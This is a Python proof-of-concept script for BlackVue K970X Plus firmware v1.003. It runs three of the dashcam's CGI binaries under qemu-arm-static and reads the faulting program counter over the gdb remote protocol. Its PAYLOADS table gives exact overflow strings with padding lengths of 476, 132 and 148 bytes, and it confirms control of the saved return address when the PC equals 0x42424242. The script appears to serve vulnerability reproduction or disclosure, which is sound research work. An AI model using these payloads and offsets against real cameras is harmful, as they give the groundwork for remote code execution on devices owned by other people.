#!/usr/bin/env python3
"""BlackVue K970X Plus v1.003 — prove the saved return address is overwritten.

This is the companion to poc.py.  poc.py works over HTTP and needs a benign
control that produces a CGI body; blackvue_gps.cgi cannot do that under
qemu-user (its scandir() fails), so for that binary the HTTP differential is
unavailable and we have to watch the crash directly.

This script runs the firmware's own CGI binary under qemu-arm-static with its
gdb stub and reads the faulting PC.  A PC of 0x42424242 means the saved return
address now holds the four 'B' bytes from the query string — i.e. the attacker
controls where the program goes next.

It talks to the gdb remote protocol directly over TCP (no gdb binary needed),
so it runs on the ARM userland side and inside the container.

Usage
    # from inside the container (the image ships qemu-arm-static):
    docker exec <container> python3 /fw/verify-pc.py blackvue_gps.cgi

    # or against a root tree with qemu-arm-static available:
    python3 verify-pc.py blackvue_gps.cgi --root /fw

Output contract: the last line is
    REPRO_VERDICT: PASS|FAIL <one line of evidence>
Exit code 0 only when the PC equals the marker.
"""
import argparse
import os
import socket
import struct
import subprocess
import sys
import time

MARKER = 0x42424242

# payloads: the same query strings poc.py sends over HTTP
PAYLOADS = {
    "blackvue_gps.cgi": "del=" + "A" * 476 + "BBBB",
    "blackvue_log.cgi": "path=d:" + "A" * 132 + "BBBB",
    "blackvue_vod.cgi": "path=d:" + "A" * 148 + "BBBB",
}

# gdb remote protocol packets we need
def _pkt(data: bytes) -> bytes:
    return b"$" + data + b"#" + f"{sum(data) & 0xFF:02x}".encode()


def _recv_pkt(sock: socket.socket) -> bytes:
    """Read one RSP packet, ack it, return the payload."""
    buf = b""
    while True:
        ch = sock.recv(1)
        if not ch:
            return b""
        if ch == b"$":
            buf = b""
            while True:
                c = sock.recv(1)
                if not c or c == b"#":
                    break
                buf += c
            sock.recv(2)                       # checksum
            sock.sendall(b"+")
            return buf
        # else: stray ack / '$' noise, keep reading


def _cmd(sock: socket.socket, data: str) -> bytes:
    sock.sendall(_pkt(data.encode()))
    return _recv_pkt(sock)


def read_registers(port: int) -> dict:
    """Attach to the stub, drive the CGI to its crash, read the register file.

    qemu's gdb stub sends no greeting: the client speaks first.  `?` asks why
    the target stopped; `c` runs it, which is what actually executes the CGI and
    hits the overflow.
    """
    with socket.create_connection(("127.0.0.1", port), timeout=20) as s:
        s.settimeout(20)
        _cmd(s, "?")                            # why stopped (initial state)
        _cmd(s, "c")                            # continue -> runs to SIGSEGV
        reply = _cmd(s, "g")                    # read all registers
        if not reply or reply[0:1] == b"E":
            return {}
        # 32-bit ARM: r0-r15 then 12 bytes of fpa, all little-endian hex
        try:
            raw = bytes.fromhex(reply.decode())
        except ValueError:
            return {}
        if len(raw) < 16 * 4:
            return {}
        regs = {}
        names = [f"r{i}" for i in range(13)] + ["sp", "lr", "pc"]
        for i, name in enumerate(names):
            regs[name] = struct.unpack_from("<I", raw, i * 4)[0]
        return regs


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("cgi", help="blackvue_gps.cgi / blackvue_log.cgi / blackvue_vod.cgi")
    ap.add_argument("--root", default="/fw", help="firmware root (default /fw)")
    ap.add_argument("--port", type=int, default=12345, help="gdb stub port")
    args = ap.parse_args()

    if args.cgi not in PAYLOADS:
        print(f"unknown cgi: {args.cgi}; known: {list(PAYLOADS)}")
        return 2

    cgi = f"{args.root}/data/res/System/www/{args.cgi}"
    qemu = f"{args.root}/usr/bin/qemu-arm-static"
    if not os.path.exists(cgi):
        print(f"REPRO_VERDICT: FAIL cgi not found: {cgi}")
        return 1
    if not os.path.exists(qemu):
        print(f"REPRO_VERDICT: FAIL qemu-arm-static not found: {qemu}")
        return 1

    env = dict(os.environ)
    env["QEMU_LD_PREFIX"] = args.root
    env["LD_LIBRARY_PATH"] = "/lib:/customer/lib"
    env["QUERY_STRING"] = PAYLOADS[args.cgi]

    print(f"cgi          : {args.cgi}")
    print(f"query length : {len(PAYLOADS[args.cgi])} bytes")
    print(f"qemu         : {qemu} -g {args.port}")

    proc = subprocess.Popen([qemu, "-g", str(args.port), cgi],
                            env=env, stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
    try:
        # qemu's stub accepts exactly ONE connection and resets any probe that
        # connects and drops, so retry the real attach instead of probing first.
        regs = {}
        for attempt in range(40):
            try:
                regs = read_registers(args.port)
                break
            except (ConnectionError, OSError):
                time.sleep(0.25)
    finally:
        proc.kill()
        proc.wait(timeout=10)

    if not regs:
        print("REPRO_VERDICT: FAIL could not read the register file from the gdb stub")
        return 1

    pc = regs["pc"]
    print(f"faulting pc  : 0x{pc:08x}")
    print(f"lr           : 0x{regs['lr']:08x}")
    print(f"sp           : 0x{regs['sp']:08x}")

    if pc == MARKER:
        print(f"REPRO_VERDICT: PASS {args.cgi}: saved return address overwritten, "
              f"pc=0x{pc:08x} == marker")
        return 0
    print(f"REPRO_VERDICT: FAIL {args.cgi}: pc is 0x{pc:08x}, not the 0x{MARKER:08x} "
          f"marker — return address not controlled")
    return 1


if __name__ == "__main__":
    sys.exit(main())
